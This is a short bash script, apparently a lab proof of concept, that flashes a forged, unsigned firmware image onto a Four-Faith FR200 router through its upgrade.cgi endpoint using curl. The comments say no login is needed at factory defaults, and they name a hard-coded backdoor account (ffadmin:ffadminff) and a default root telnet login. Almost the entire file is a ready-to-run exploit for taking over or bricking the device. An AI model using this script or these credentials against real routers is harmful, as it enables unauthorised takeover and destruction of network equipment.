#!/usr/bin/env bash
# B04-13 - Four-Faith FR200-3x36 (FR200 v1.0, build 2020-12-25): POST an unsigned firmware image to
# the vendor web server's upgrade endpoint.  For isolated lab devices only: the device flashes
# whatever is posted (no signature / CRC check), a non-bootable image bricks it.
#
#   DEVICE   device address (factory default LAN IP: 192.168.4.1)
#   IMAGE    file to flash (e.g. built by make_forged_image.py)
#   MODE     "default"  -> factory-default NVRAM: httpd needs NO credentials at all (also accepts
#                         admin:admin, a wrong password, or ffadmin:ffadminff)
#             "changed"  -> administrator password already changed: use the hard-coded account
#                         ffadmin:ffadminff (the old admin:admin is rejected)
DEVICE=${DEVICE:-192.168.4.1}
IMAGE=${IMAGE:-forged_uimage.bin}
MODE=${MODE:-default}
case "$MODE" in
  default) AUTH=() ;;
  changed) AUTH=(-u ffadmin:ffadminff) ;;
  *) echo "MODE must be default|changed" >&2; exit 2 ;;
esac
# 1) what the browser does on the "Firmware Upgrade" page: the response is the vendor
#    "Upgrade successful. Unit is rebooting now..." page (HTTP 200)
curl -i --max-time 120 "${AUTH[@]}" \
     -H "Referer: http://$DEVICE/Upgrade.asp" \
     -F "file=@$IMAGE;type=application/octet-stream" \
     "http://$DEVICE/upgrade.cgi"
# 2) same device, root shell over telnet (telnetd is enabled by default, TCP/23): login admin / admin
#    telnet $DEVICE
